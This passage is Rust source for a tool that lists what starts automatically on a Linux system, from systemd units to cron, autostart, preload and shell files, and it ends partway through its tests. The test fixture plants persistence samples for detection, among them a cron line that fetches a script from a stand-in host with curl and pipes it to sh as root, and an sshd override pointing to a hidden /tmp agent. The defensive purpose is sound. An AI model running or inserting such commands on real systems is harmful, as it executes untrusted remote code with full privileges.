//! What starts automatically on a Linux system. Everything is read from files under `root`
//! (`/` for this computer, or a mounted disk), so it never runs a program.
//!
//! Covered: systemd units that are enabled (including drop-in files that replace
//! `ExecStart`), timers, cron (system files, cron.d, the periodic folders and user crontabs),
//! desktop autostart files, rc.local, ld.so.preload, init scripts linked into runlevels
//! 2, 3 and 5, and shell startup files (system-wide and in every readable home folder).
//! The less common places are in `places`.

use crate::fileinfo::{Cache, inspect};
use crate::model::{Entry, Kind};
use std::collections::HashMap;
use std::path::{Path, PathBuf};

mod places;

pub struct Linux<'a> {
    pub root: PathBuf,
    pub entries: Vec<Entry>,
    pub gaps: Vec<String>,
    /// Kinds with a place that could not be read.
    pub incomplete: Vec<Kind>,
    pub cache: &'a mut Cache,
    /// The files that set an entry up (its position in `entries`): a unit file, a crontab.
    origins: HashMap<usize, Vec<String>>,
}

/// `/etc/x` as it is on the system being looked at.
fn shown(rel: &str) -> String {
    format!("/{}", rel.trim_start_matches('/'))
}

/// Folder entries sorted by name; a folder that is missing is empty, one that cannot be read
/// is a gap.
fn list(dir: &Path, rel: &str, gaps: &mut Vec<String>) -> Vec<(String, PathBuf)> {
    match std::fs::read_dir(dir) {
        Ok(rd) => {
            let mut v: Vec<(String, PathBuf)> = rd
                .flatten()
                .map(|e| (e.file_name().to_string_lossy().into_owned(), e.path()))
                .collect();
            v.sort();
            v
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Vec::new(),
        Err(e) => {
            gaps.push(format!("{}: {}", shown(rel), reason(&e)));
            Vec::new()
        }
    }
}

fn reason(e: &std::io::Error) -> String {
    if e.kind() == std::io::ErrorKind::PermissionDenied {
        "not readable without root".into()
    } else {
        e.to_string()
    }
}

fn read(path: &Path, rel: &str, gaps: &mut Vec<String>) -> Option<String> {
    match std::fs::read(path) {
        Ok(b) => Some(String::from_utf8_lossy(&b).into_owned()),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => {
            gaps.push(format!("{}: {}", shown(rel), reason(&e)));
            None
        }
    }
}

const PATH_DIRS: [&str; 6] = [
    "usr/local/sbin",
    "usr/local/bin",
    "usr/sbin",
    "usr/bin",
    "sbin",
    "bin",
];

impl Linux<'_> {
    /// Says which files (paths under the root) set up the entry added last.
    fn defined_by(&mut self, files: Vec<String>) {
        if let Some(last) = self.entries.len().checked_sub(1) {
            self.origins.insert(last, files);
        }
    }

    fn file(&mut self, rel: &str) -> crate::model::FileInfo {
        let p = self.root.join(resolve(&self.root, rel));
        inspect(&p, &shown(rel), self.cache, false)
    }

    /// Looks up a bare program name in the usual folders.
    fn on_path(&self, name: &str) -> Option<String> {
        PATH_DIRS
            .iter()
            .map(|d| format!("{d}/{name}"))
            .find(|rel| self.root.join(resolve(&self.root, rel)).exists())
            .map(|rel| shown(&rel))
    }

    /// The program a shell-style command starts: the first word, without systemd's
    /// prefixes or `VAR=value` settings, looked up in the usual folders when it has no path.
    /// For an interpreter given a script (`python3 /opt/a.py`, `bash /x.sh`, `env x`), the
    /// script is the target: editing it changes nothing else.
    fn program(&self, command: &str) -> Option<String> {
        let words = split_words(command);
        let mut i = words.iter().position(|w| {
            let w = w.trim_start_matches(['-', '@', '+', '!', ':']);
            !w.is_empty() && !(w.contains('=') && !w.starts_with('/'))
        })?;
        let mut first = words[i]
            .trim_start_matches(['-', '@', '+', '!', ':'])
            .to_string();
        // env [VAR=x] [-opts] program
        if first.rsplit('/').next() == Some("env") {
            i = (i + 1..words.len())
                .find(|&k| !words[k].starts_with('-') && !words[k].contains('='))?;
            first = words[i].clone();
        }
        let path = if first.starts_with('/') {
            first.clone()
        } else if first.contains('/') || first.starts_with('$') {
            return None;
        } else {
            self.on_path(&first)?
        };
        let name = path.rsplit('/').next().unwrap_or("");
        let interpreter = matches!(
            name,
            "sh" | "bash" | "dash" | "zsh" | "ksh" | "perl" | "ruby" | "node" | "php"
        ) || name.starts_with("python");
        if interpreter {
            let rest = &words[i + 1..];
            // `sh -c '...'`, `bash -lc`, `sh -ec`, `perl -e`, `python3 -m x`: inline code or
            // a module, so the interpreter is all there is. (For sh and bash, -e only means
            // "stop on errors".)
            let shell = matches!(name, "sh" | "bash" | "dash" | "zsh" | "ksh");
            let inline = |w: &String| match w.strip_prefix('-') {
                Some(f) if !f.is_empty() && f.chars().all(|c| c.is_ascii_alphanumeric()) => {
                    f.contains('c')
                        || f.contains('m')
                        || (!shell && (f.contains('e') || f.contains('p')))
                }
                _ => matches!(w.as_str(), "--command" | "--eval" | "--print"),
            };
            if !rest.iter().any(inline)
                && let Some(script) = rest
                    .iter()
                    .find(|w| !w.starts_with('-'))
                    .filter(|w| w.starts_with('/'))
            {
                return Some(script.clone());
            }
        }
        Some(path)
    }

    fn add(
        &mut self,
        kind: Kind,
        location: String,
        name: String,
        command: String,
        detail: Option<String>,
    ) {
        // A shell expression (cron runs its lines through sh) runs several programs: the
        // first one says little, so the line itself is the record.
        // Redirections (`>/dev/null 2>&1`) do not run anything, so they are left out first.
        let plain = without_redirections(&command);
        let shell = matches!(
            kind,
            Kind::Cron | Kind::Anacron | Kind::Pam | Kind::NetworkHook
        ) && ["&", "|", ";", "`", "$(", "<("]
            .iter()
            .any(|op| plain.contains(op));
        let file = if shell {
            None
        } else {
            self.program(&plain).map(|p| self.file(&p))
        };
        self.entries.push(Entry {
            kind,
            location,
            name,
            command,
            detail,
            file,
            definition: None,
            packaged: false,
        });
    }

    /// An entry whose "command" is a file itself (scripts, startup files).
    fn add_file(&mut self, kind: Kind, rel: &str, detail: Option<String>) {
        let file = Some(self.file(rel));
        self.entries.push(Entry {
            kind,
            location: shown(rel.rsplit_once('/').map_or("", |(d, _)| d)),
            name: rel.rsplit('/').next().unwrap_or(rel).to_string(),
            command: shown(rel),
            detail,
            file,
            definition: None,
            packaged: false,
        });
        self.defined_by(vec![rel.to_string()]);
    }

    /// Home folders that can be read. One that cannot is reported once, not file by file.
    fn homes(&mut self) -> Vec<String> {
        let mut v: Vec<String> = list(&self.root.join("home"), "home", &mut self.gaps)
            .into_iter()
            .filter(|(_, p)| p.is_dir())
            .map(|(n, _)| format!("home/{n}"))
            .collect();
        if self.root.join("root").is_dir() {
            v.push("root".into());
        }
        // Accounts with a login shell whose home is elsewhere (/srv/app, /var/lib/x).
        if let Ok(passwd) = std::fs::read_to_string(self.root.join("etc/passwd")) {
            for line in passwd.lines() {
                let f: Vec<&str> = line.split(':').collect();
                if f.len() < 7
                    || f[6].ends_with("nologin")
                    || f[6].ends_with("false")
                    || f[6].ends_with("sync")
                    || f[6].ends_with("halt")
                    || f[6].ends_with("shutdown")
                {
                    continue;
                }
                let home = f[5].trim_matches('/');
                if !home.is_empty() && !v.iter().any(|h| h == home) && self.root.join(home).is_dir()
                {
                    v.push(home.to_string());
                }
            }
        }
        v.retain(|h| match std::fs::read_dir(self.root.join(h)) {
            Ok(_) => true,
            Err(e) => {
                self.gaps.push(format!(
                    "{}: {} (its startup files were not checked)",
                    shown(h),
                    reason(&e)
                ));
                false
            }
        });
        v
    }

    pub fn collect(&mut self) {
        let sections: [crate::model::Section<Self>; 14] = [
            (Self::systemd, &[Kind::Systemd]),
            (Self::cron, &[Kind::Cron]),
            (Self::autostart, &[Kind::Autostart]),
            (Self::rc, &[Kind::RcLocal, Kind::Preload, Kind::InitScript]),
            (Self::shells, &[Kind::ShellStartup]),
            (Self::anacron, &[Kind::Anacron]),
            (Self::at_jobs, &[Kind::AtJob]),
            (Self::generators, &[Kind::Generator]),
            (Self::udev, &[Kind::Udev]),
            (Self::kernel_modules, &[Kind::KernelModule]),
            (Self::pam, &[Kind::Pam]),
            (Self::network_hooks, &[Kind::NetworkHook]),
            (Self::login_messages, &[Kind::LoginMessage]),
            (Self::sessions, &[Kind::SessionScript]),
        ];
        for (section, kinds) in sections {
            let before = self.gaps.len();
            section(self);
            if self.gaps.len() > before {
                self.incomplete.extend_from_slice(kinds);
            }
        }
        self.check_packages();
    }

    // ---- systemd ----

    fn unit_dirs(user: Option<&str>) -> Vec<String> {
        // In systemd's order: the first one holding a unit wins.
        match user {
            None => [
                "etc/systemd/system.control",
                "run/systemd/system.control",
                "etc/systemd/system",
                "run/systemd/system",
                "usr/local/lib/systemd/system",
                "usr/lib/systemd/system",
                "lib/systemd/system",
            ]
            .map(String::from)
            .to_vec(),
            Some(home) => vec![
                format!("{home}/.config/systemd/user"),
                "etc/systemd/user".into(),
                "usr/local/lib/systemd/user".into(),
                "usr/lib/systemd/user".into(),
                "lib/systemd/user".into(),
            ],
        }
    }

    /// The files that define a unit: its unit file, then its drop-ins in the order systemd
    /// applies them. `None` when the unit is masked (linked to /dev/null).
    fn unit_files(
        &mut self,
        unit: &str,
        dirs: &[String],
        entry: Option<&str>,
    ) -> Option<Vec<String>> {
        let (stem, ext) = unit.rsplit_once('.').unwrap_or((unit, ""));
        // foo@a.b.service -> foo@.service
        let template = stem.split_once('@').map(|(a, _)| format!("{a}@.{ext}"));
        let mut main = None;
        // By name first, as systemd does: a unit in /etc replaces the vendor one even when
        // the .wants link still points at the vendor file.
        for d in dirs {
            let rel = format!("{d}/{unit}");
            if std::fs::symlink_metadata(self.root.join(&rel)).is_err() {
                continue;
            }
            let r = resolve(&self.root, &rel);
            if r == "dev/null" {
                return None;
            }
            if self.root.join(&r).is_file() {
                main = Some(r);
                break;
            }
        }
        // Then what the .wants entry points to (an alias, or a plain file put there).
        if main.is_none()
            && let Some(e) = entry
        {
            let r = resolve(&self.root, e);
            if r == "dev/null" {
                return None;
            }
            if self.root.join(&r).is_file() {
                main = Some(r);
            }
        }
        if main.is_none()
            && let Some(t) = &template
        {
            main = dirs
                .iter()
                .map(|d| format!("{d}/{t}"))
                .find(|rel| self.root.join(resolve(&self.root, rel)).is_file())
                .map(|rel| resolve(&self.root, &rel));
        }
        // Drop-in folders, general to specific: service.d, a-.service.d, a-b-.service.d,
        // foo@.service.d, then the unit's own.
        let mut names = vec![format!("{ext}.d")];
        let base = stem.split('@').next().unwrap_or(stem);
        let parts: Vec<&str> = base.split('-').collect();
        for n in 1..parts.len() {
            names.push(format!("{}-.{ext}.d", parts[..n].join("-")));
        }
        if let Some(t) = &template {
            names.push(format!("{t}.d"));
        }
        names.push(format!("{unit}.d"));
        let mut dropins: Vec<(String, String)> = Vec::new();
        for name in &names {
            for d in dirs.iter().rev() {
                let rel = format!("{d}/{name}");
                for (file, _) in list(&self.root.join(&rel), &rel, &mut self.gaps) {
                    if file.ends_with(".conf") {
                        dropins.retain(|(n, _)| *n != file);
                        dropins.push((file.clone(), format!("{rel}/{file}")));
                    }
                }
            }
        }
        dropins.sort();
        let mut files: Vec<String> = main.into_iter().collect();
        files.extend(dropins.into_iter().map(|(_, p)| p));
        Some(files.iter().map(|f| shown(f)).collect())
    }

    /// The `ExecStart=` lines in effect, from the [Service] sections of the files in order.
    /// An empty `ExecStart=` clears the ones before it, as systemd does.
    fn exec_start(&mut self, files: &[String]) -> Vec<String> {
        let mut exec = Vec::new();
        for f in files {
            let rel = f.trim_start_matches('/');
            let Some(text) = read(
                &self.root.join(resolve(&self.root, rel)),
                rel,
                &mut self.gaps,
            ) else {
                continue;
            };
            let mut section = String::new();
            for line in text.lines().map(str::trim) {
                if line.starts_with('[') {
                    section = line.to_string();
                } else if section == "[Service]"
                    && let Some(v) = line.strip_prefix("ExecStart=")
                {
                    if v.trim().is_empty() {
                        exec.clear();
                    } else {
                        exec.push(v.trim().to_string());
                    }
                }
            }
        }
        exec
    }

    /// A fingerprint of every line of the given files, so that any change in a unit or
    /// its drop-ins (ExecStartPre, User, Environment, a schedule) is noticed.
    fn definition(&self, files: &[String]) -> Option<String> {
        use sha2::{Digest, Sha256};
        if files.is_empty() {
            return None;
        }
        let mut h = Sha256::new();
        for f in files {
            h.update(f.as_bytes());
            h.update([0]);
            h.update(
                std::fs::read(
                    self.root
                        .join(resolve(&self.root, f.trim_start_matches('/'))),
                )
                .unwrap_or_default(),
            );
            h.update([0]);
        }
        Some(h.finalize().iter().map(|b| format!("{b:02x}")).collect())
    }

    /// The last value of `key=` in a unit's files (shown paths, as `unit_files` returns them).
    fn setting(&mut self, files: &[String], key: &str) -> Option<String> {
        let mut found = None;
        let prefix = format!("{key}=");
        for f in files {
            let rel = f.trim_start_matches('/');
            let Some(text) = read(
                &self.root.join(resolve(&self.root, rel)),
                rel,
                &mut self.gaps,
            ) else {
                continue;
            };
            for line in text.lines().map(str::trim) {
                if let Some(v) = line.strip_prefix(&prefix) {
                    found = Some(v.trim().to_string()).filter(|v| !v.is_empty());
                }
            }
        }
        found
    }

    fn systemd(&mut self) {
        // Folders whose *.wants and *.requires folders enable units: the administrator's,
        // and the ones packages ship.
        let mut scopes: Vec<(Option<String>, String)> = Vec::new();
        for base in [
            "etc/systemd/system",
            "run/systemd/system",
            "usr/local/lib/systemd/system",
            "usr/lib/systemd/system",
            "lib/systemd/system",
        ] {
            scopes.push((None, base.into()));
        }
        for base in [
            "etc/systemd/user",
            "usr/local/lib/systemd/user",
            "usr/lib/systemd/user",
            "lib/systemd/user",
        ] {
            scopes.push((Some("-".into()), base.into()));
        }
        for h in self.homes() {
            scopes.push((Some(h.clone()), format!("{h}/.config/systemd/user")));
        }
        // /lib is often a link to /usr/lib: read each real folder once.
        let mut seen = std::collections::HashSet::new();
        for (home, base) in scopes {
            if !seen.insert(resolve(&self.root, &base)) {
                continue;
            }
            let dirs = Self::unit_dirs(home.as_deref());
            for (wants, wpath) in list(&self.root.join(&base), &base, &mut self.gaps) {
                let Some(target) = wants
                    .strip_suffix(".wants")
                    .or_else(|| wants.strip_suffix(".requires"))
                else {
                    continue;
                };
                // initrd targets run only inside the initramfs, before the real system starts.
                if !wpath.is_dir() || target.starts_with("initrd") {
                    continue;
                }
                let rel = format!("{base}/{wants}");
                for (unit, _) in list(&wpath, &rel, &mut self.gaps) {
                    let entry_rel = format!("{rel}/{unit}");
                    let Some(files) = self.unit_files(&unit, &dirs, Some(&entry_rel)) else {
                        continue; // masked: it does not start
                    };
                    let mut detail = format!("enabled for {target}");
                    if files.len() > 1 {
                        detail.push_str(&format!("; changed by {}", files[1..].join(", ")));
                    }
                    let mut defined_by = files.clone();
                    let (stem, ext) = unit.rsplit_once('.').unwrap_or((unit.as_str(), ""));
                    let command = match ext {
                        "timer" | "socket" | "path" => {
                            // These start a service: the one named by Unit= (Service= for
                            // sockets), else the one with the same name; Accept=yes sockets
                            // start a template instance per connection.
                            let key = if ext == "socket" { "Service" } else { "Unit" };
                            let accept = ext == "socket"
                                && self
                                    .setting(&files, "Accept")
                                    .is_some_and(|a| a == "yes" || a == "true");
                            let service = self.setting(&files, key).unwrap_or_else(|| {
                                if accept {
                                    format!("{stem}@.service")
                                } else {
                                    format!("{stem}.service")
                                }
                            });
                            let sfiles = self.unit_files(&service, &dirs, None).unwrap_or_default();
                            let e = self.exec_start(&sfiles);
                            defined_by.extend(sfiles);
                            let why = match ext {
                                "timer" => "on its schedule",
                                "socket" => "when its socket is used",
                                _ => "when its path changes",
                            };
                            detail.push_str(&format!("; starts {service} {why}"));
                            e.join(" ; ")
                        }
                        "target" => {
                            "(a target: it groups other units and runs nothing itself)".to_string()
                        }
                        "mount" | "automount" | "swap" => format!(
                            "(mounts {})",
                            self.setting(&files, "Where")
                                .or_else(|| self.setting(&files, "What"))
                                .unwrap_or_else(|| "a file system".into())
                        ),
                        _ => self.exec_start(&files).join(" ; "),
                    };
                    let command = if command.is_empty() {
                        "(no ExecStart found)".to_string()
                    } else {
                        command
                    };
                    let definition = self.definition(&defined_by);
                    self.add(
                        Kind::Systemd,
                        shown(&rel),
                        unit.clone(),
                        command,
                        Some(detail),
                    );
                    if let Some(last) = self.entries.last_mut() {
                        last.definition = definition;
                    }
                    self.defined_by(defined_by);
                }
            }
        }
    }

    // ---- cron ----

    fn crontab(&mut self, rel: &str, system: bool) {
        let Some(text) = read(
            &self.root.join(resolve(&self.root, rel)),
            rel,
            &mut self.gaps,
        ) else {
            return;
        };
        for line in text.lines().map(str::trim) {
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let words: Vec<&str> = line.split_whitespace().collect();
            let first = words[0];
            if first.contains('=') && !first.starts_with('@') {
                continue; // a variable, like PATH=...
            }
            let schedule_len = if first.starts_with('@') { 1 } else { 5 };
            let skip = schedule_len + usize::from(system);
            if words.len() <= skip {
                continue;
            }
            let schedule = words[..schedule_len].join(" ");
            let user = if system {
                words[schedule_len]
            } else {
                rel.rsplit('/').next().unwrap_or("")
            };
            let command = words[skip..].join(" ");
            let detail = Some(format!("{schedule}, as {user}"));
            self.add(Kind::Cron, shown(rel), words.join(" "), command, detail);
            self.defined_by(vec![rel.to_string()]);
        }
    }

    fn cron(&mut self) {
        self.crontab("etc/crontab", true);
        for (name, p) in list(&self.root.join("etc/cron.d"), "etc/cron.d", &mut self.gaps) {
            if p.is_file() && !name.starts_with('.') {
                self.crontab(&format!("etc/cron.d/{name}"), true);
            }
        }
        for period in ["hourly", "daily", "weekly", "monthly"] {
            let rel = format!("etc/cron.{period}");
            for (name, p) in list(&self.root.join(&rel), &rel, &mut self.gaps) {
                if p.is_file() && !name.starts_with('.') && name != "placeholder" {
                    self.add_file(
                        Kind::Cron,
                        &format!("{rel}/{name}"),
                        Some(format!("runs {period}")),
                    );
                }
            }
        }
        for spool in ["var/spool/cron/crontabs", "var/spool/cron"] {
            for (name, p) in list(&self.root.join(spool), spool, &mut self.gaps) {
                if p.is_file() {
                    self.crontab(&format!("{spool}/{name}"), false);
                }
            }
        }
    }

    // ---- desktop autostart ----

    fn desktop(&mut self, rel: &str) {
        let Some(text) = read(
            &self.root.join(resolve(&self.root, rel)),
            rel,
            &mut self.gaps,
        ) else {
            return;
        };
        let mut exec = None;
        let mut off = false;
        let mut in_entry = false;
        for line in text.lines().map(str::trim) {
            if line.starts_with('[') {
                in_entry = line == "[Desktop Entry]";
                continue;
            }
            if !in_entry {
                continue;
            }
            match line.split_once('=') {
                Some(("Exec", v)) => exec = Some(v.trim().to_string()),
                Some(("Hidden", v)) if v.trim() == "true" => off = true,
                Some(("X-GNOME-Autostart-enabled", v)) if v.trim() == "false" => off = true,
                _ => {}
            }
        }
        let name = rel.rsplit('/').next().unwrap_or(rel).to_string();
        let location = shown(rel.rsplit_once('/').map_or("", |(d, _)| d));
        let detail = Some(if off {
            "turned off in the file".to_string()
        } else {
            "at desktop login".to_string()
        });
        let command = exec.unwrap_or_else(|| "(no Exec line)".into());
        self.add(Kind::Autostart, location, name, command, detail);
    }

    fn autostart(&mut self) {
        let mut dirs = vec!["etc/xdg/autostart".to_string()];
        dirs.extend(
            self.homes()
                .into_iter()
                .map(|h| format!("{h}/.config/autostart")),
        );
        for d in dirs {
            for (name, p) in list(&self.root.join(&d), &d, &mut self.gaps) {
                if p.is_file() && name.ends_with(".desktop") {
                    self.desktop(&format!("{d}/{name}"));
                }
            }
        }
    }

    // ---- rc.local, ld.so.preload, init scripts ----

    fn rc(&mut self) {
        if self.root.join("etc/rc.local").is_file() {
            self.add_file(
                Kind::RcLocal,
                "etc/rc.local",
                Some("runs at boot if executable".into()),
            );
        }
        if let Some(text) = read(
            &self.root.join("etc/ld.so.preload"),
            "etc/ld.so.preload",
            &mut self.gaps,
        ) {
            // One library per word; ':' also separates; '#' starts a comment.
            let libs: Vec<String> = text
                .lines()
                .map(|l| l.split('#').next().unwrap_or(""))
                .flat_map(|l| {
                    l.split([' ', '\t', ':'])
                        .map(str::to_string)
                        .collect::<Vec<_>>()
                })
                .filter(|l| !l.is_empty())
                .collect();
            for lib in libs.iter().map(String::as_str) {
                let file = Some(self.file(lib));
                self.entries.push(Entry {
                    kind: Kind::Preload,
                    location: "/etc/ld.so.preload".into(),
                    name: lib.to_string(),
                    command: lib.to_string(),
                    detail: Some("loaded into every program that starts".into()),
                    file,
                    definition: None,
                    packaged: false,
                });
            }
        }
        for level in ["2", "3", "5"] {
            let rel = format!("etc/rc{level}.d");
            for (name, p) in list(&self.root.join(&rel), &rel, &mut self.gaps) {
                if !name.starts_with('S') {
                    continue;
                }
                let script = std::fs::read_link(&p)
                    .ok()
                    .map(|l| {
                        let l = l.to_string_lossy().into_owned();
                        if l.starts_with('/') {
                            l
                        } else {
                            format!("/etc/rc{level}.d/{l}")
                        }
                    })
                    .map(|l| normalize_dots(&l))
                    .unwrap_or_else(|| shown(&format!("{rel}/{name}")));
                let file = Some(self.file(&script));
                let origin = script.trim_start_matches('/').to_string();
                self.entries.push(Entry {
                    kind: Kind::InitScript,
                    location: shown(&rel),
                    name: name.clone(),
                    command: script,
                    detail: Some(format!("starts in runlevel {level}")),
                    file,
                    definition: None,
                    packaged: false,
                });
                self.defined_by(vec![origin]);
            }
        }
    }

    // ---- shell startup files ----

    fn shells(&mut self) {
        let mut files: Vec<String> = [
            "etc/profile",
            "etc/bash.bashrc",
            "etc/bashrc",
            "etc/zsh/zshrc",
            "etc/zshrc",
            "etc/zsh/zprofile",
        ]
        .map(String::from)
        .to_vec();
        for (name, p) in list(
            &self.root.join("etc/profile.d"),
            "etc/profile.d",
            &mut self.gaps,
        ) {
            if p.is_file() {
                files.push(format!("etc/profile.d/{name}"));
            }
        }
        for h in self.homes() {
            for f in [
                ".profile",
                ".bashrc",
                ".bash_profile",
                ".bash_login",
                ".zshrc",
                ".zprofile",
                ".zlogin",
                ".config/fish/config.fish",
            ] {
                files.push(format!("{h}/{f}"));
            }
        }
        for rel in files {
            let p = self.root.join(&rel);
            match std::fs::metadata(&p) {
                Ok(m) if m.is_file() => self.add_file(
                    Kind::ShellStartup,
                    &rel,
                    Some("runs when a shell starts".into()),
                ),
                Ok(_) => {}
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => self.gaps.push(format!("{}: {}", shown(&rel), reason(&e))),
            }
        }
    }
}

/// The command without shell redirections: `>x`, `>> x`, `2>&1`, `</dev/null`, `&>x`.
fn without_redirections(command: &str) -> String {
    let words = split_words_raw(command);
    let mut out: Vec<&str> = Vec::new();
    let mut skip_next = false;
    for w in &words {
        if skip_next {
            skip_next = false;
            continue;
        }
        let body = w.trim_start_matches(|c: char| c.is_ascii_digit());
        let body = body
            .strip_prefix('&')
            .filter(|b| b.starts_with('>'))
            .unwrap_or(body);
        let rest = body
            .strip_prefix(">>")
            .or_else(|| body.strip_prefix('>'))
            .or_else(|| body.strip_prefix('<'));
        match rest {
            // process substitution, not a redirection
            Some(r) if r.starts_with('(') => out.push(w),
            Some(r) => {
                // `> file`: the target is the next word. `>&2`, `2>&1`: no target word.
                skip_next = r.is_empty();
            }
            None => out.push(w),
        }
    }
    out.join(" ")
}

/// Splits on spaces outside quotes, keeping the quotes (so the result can be joined back).
fn split_words_raw(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    for c in s.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => {
                quote = None;
                cur.push(c);
            }
            (None, '"' | '\'') => {
                quote = Some(c);
                cur.push(c);
            }
            (None, c) if c.is_whitespace() => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            (_, c) => cur.push(c),
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// Splits a command line into words, keeping quoted parts together.
fn split_words(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let mut any = false;
    for c in s.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (None, '"' | '\'') => {
                quote = Some(c);
                any = true;
            }
            (None, c) if c.is_whitespace() => {
                if any {
                    out.push(std::mem::take(&mut cur));
                    any = false;
                }
            }
            (_, c) => {
                cur.push(c);
                any = true;
            }
        }
    }
    if any {
        out.push(cur);
    }
    out
}

/// Follows symbolic links inside `root`, so that an absolute link target such as
/// `/usr/lib/x` means `root/usr/lib/x` and never a file of the computer running BootWatch.
/// Returns the path relative to `root`, without a leading slash.
pub fn resolve(root: &Path, rel: &str) -> String {
    let mut todo: Vec<String> = rel
        .split('/')
        .filter(|p| !p.is_empty())
        .rev()
        .map(String::from)
        .collect();
    let mut cur: Vec<String> = Vec::new();
    let mut hops = 0;
    while let Some(part) = todo.pop() {
        match part.as_str() {
            "." => continue,
            ".." => {
                cur.pop();
                continue;
            }
            _ => cur.push(part),
        }
        let here = root.join(cur.join("/"));
        if let Ok(target) = std::fs::read_link(&here) {
            hops += 1;
            if hops > 40 {
                break; // a loop of links
            }
            cur.pop();
            let t = target.to_string_lossy().replace('\\', "/");
            if t.starts_with('/') {
                cur.clear();
            }
            todo.extend(
                t.split('/')
                    .filter(|p| !p.is_empty())
                    .rev()
                    .map(String::from),
            );
        }
    }
    cur.join("/")
}

/// `/etc/rc3.d/../init.d/x` -> `/etc/init.d/x`.
fn normalize_dots(p: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for part in p.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            x => parts.push(x),
        }
    }
    format!("/{}", parts.join("/"))
}

/// Collects everything under `root`.
pub fn collect(root: &Path, cache: &mut Cache) -> (Vec<Entry>, Vec<String>, Vec<Kind>) {
    let mut l = Linux {
        root: root.to_path_buf(),
        entries: Vec::new(),
        gaps: Vec::new(),
        incomplete: Vec::new(),
        cache,
        origins: HashMap::new(),
    };
    l.collect();
    l.gaps.sort();
    l.gaps.dedup();
    (l.entries, l.gaps, l.incomplete)
}

/// Whether this process runs as root, from /proc (no C library call needed).
pub fn is_root() -> bool {
    std::fs::read_to_string("/proc/self/status")
        .ok()
        .and_then(|s| {
            s.lines()
                .find(|l| l.starts_with("Uid:"))
                .and_then(|l| l.split_whitespace().nth(2).map(|u| u == "0"))
        })
        .unwrap_or(false)
}

#[cfg(test)]
pub mod tests {
    use super::*;

    fn write(root: &Path, rel: &str, text: &str) {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    /// A small Linux system with one thing of each kind.
    pub fn sample(root: &Path) {
        write(root, "usr/bin/sshd", "binary");
        write(root, "usr/bin/backup", "binary");
        write(
            root,
            "usr/lib/systemd/system/ssh.service",
            "[Service]\nExecStart=/usr/bin/sshd -D\n",
        );
        write(
            root,
            "etc/systemd/system/multi-user.target.wants/ssh.service",
            "[Service]\nExecStart=/usr/bin/sshd -D\n",
        );
        // a drop-in that replaces the command
        write(
            root,
            "etc/systemd/system/ssh.service.d/override.conf",
            "[Service]\nExecStart=\nExecStart=/tmp/.x/agent\n",
        );
        write(
            root,
            "usr/lib/systemd/system/backup.service",
            "[Service]\nExecStart=-/usr/bin/backup --all\n",
        );
        write(
            root,
            "etc/systemd/system/timers.target.wants/backup.timer",
            "[Timer]\nOnCalendar=daily\n",
        );
        write(
            root,
            "etc/crontab",
            "SHELL=/bin/sh\n# m h dom mon dow user command\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        );
        write(
            root,
            "etc/cron.d/updater",
            "@reboot root curl -s http://example.invalid/x | sh\n",
        );
        write(root, "etc/cron.daily/logrotate", "#!/bin/sh\n");
        write(
            root,
            "etc/xdg/autostart/tray.desktop",
            "[Desktop Entry]\nExec=/usr/bin/backup --tray\n",
        );
        write(
            root,
            "home/ann/.config/autostart/off.desktop",
            "[Desktop Entry]\nExec=/usr/bin/backup\nHidden=true\n",
        );
        write(root, "home/ann/.bashrc", "alias ll='ls -l'\n");
        write(root, "etc/profile", "export PATH\n");
        write(root, "etc/ld.so.preload", "/usr/lib/libhook.so\n");
        write(root, "etc/rc.local", "#!/bin/sh\nexit 0\n");
    }

    #[test]
    fn an_unreadable_place_marks_only_its_own_kind() {
        let dir = tempfile::tempdir().unwrap();
        // A file where a folder should be cannot be listed, as root or not.
        write(dir.path(), "etc/cron.d", "not a folder\n");
        write(dir.path(), "etc/rc.local", "#!/bin/sh\nexit 0\n");
        let mut cache = Cache::default();
        let (_, gaps, incomplete) = collect(dir.path(), &mut cache);
        assert!(
            gaps.iter().any(|g| g.starts_with("/etc/cron.d")),
            "{gaps:?}"
        );
        assert_eq!(incomplete, [Kind::Cron]);
    }

    #[test]
    fn finds_each_kind() {
        let dir = tempfile::tempdir().unwrap();
        sample(dir.path());
        let mut cache = Cache::default();
        let (entries, gaps, incomplete) = collect(dir.path(), &mut cache);
        assert!(gaps.is_empty(), "{gaps:?}");
        assert!(incomplete.is_empty(), "{incomplete:?}");
        let find = |k: Kind, name: &str| {
            entries
                .iter()
                .find(|e| e.kind == k && e.name == name)
                .unwrap_or_else(|| panic!("{name}: {entries:#?}"))
        };

        let ssh = find(Kind::Systemd, "ssh.service");
        // the drop-in replaced ExecStart
        assert_eq!(ssh.command, "/tmp/.x/agent");
        assert!(
            ssh.detail
                .as_deref()
                .unwrap()
                .contains("changed by /etc/systemd/system/ssh.service.d/override.conf")
        );
        assert_eq!(ssh.file.as_ref().unwrap().path, "/tmp/.x/agent");
        assert!(!ssh.file.as_ref().unwrap().exists);

        let timer = find(Kind::Systemd, "backup.timer");
        assert_eq!(timer.command, "-/usr/bin/backup --all");
        assert_eq!(timer.file.as_ref().unwrap().path, "/usr/bin/backup");
        assert!(timer.file.as_ref().unwrap().exists);

        let hourly = entries
            .iter()
            .find(|e| e.kind == Kind::Cron && e.location == "/etc/crontab")
            .unwrap();
        assert_eq!(
            hourly.command,
            "cd / && run-parts --report /etc/cron.hourly"
        );
        assert_eq!(hourly.detail.as_deref(), Some("17 * * * *, as root"));
        let reboot = entries
            .iter()
            .find(|e| e.kind == Kind::Cron && e.location == "/etc/cron.d/updater")
            .unwrap();
        assert_eq!(reboot.detail.as_deref(), Some("@reboot, as root"));
